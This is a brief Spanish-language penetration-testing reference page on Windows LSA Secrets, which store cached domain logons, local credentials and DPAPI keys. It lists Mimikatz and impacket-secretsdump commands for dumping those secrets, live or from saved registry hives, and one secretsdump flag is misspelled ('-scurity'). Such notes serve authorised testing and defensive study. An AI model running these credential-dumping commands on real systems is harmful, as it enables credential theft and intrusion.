# LSA Secrets

* Almacenamiento protegido donde se almacena la información crítica utilizada por el SYSTEM LSA. Contiene:
  * Registro de dominio en caché
  * Credenciales de usuario local
  * Clave de usuario y máquina DPAPI, etc.
* &#x20;Esto se puede encontrar en el Registro; sin embargo, se requiere el privilegio SYSTEM:  \
  • SECURITY\Política\Secrets

<figure><img src="../../../.gitbook/assets/image (13).png" alt=""><figcaption></figcaption></figure>

## Lsa Secrets: Dumping - Mimikatz - Online

```sh
./mimikatz.exe token::elevate
```

```sh
./mimikatz.exe lsadump::secrets
```

## Lsa Secrets: Dumping - Mimikatz - Offline

```sh
./mimikatz.exe lsadump::secrets /system:C:\hives\SystemHive.hiv /security:C:\hives\SecurityHive.hiv
```

## Lsa Secrets: Dumping - secretsdump

```sh
impacket-secretsdump -scurity "C:\hives\SecurityHive.hiv" -system "C:\hives\SystemHive.hiv"
```
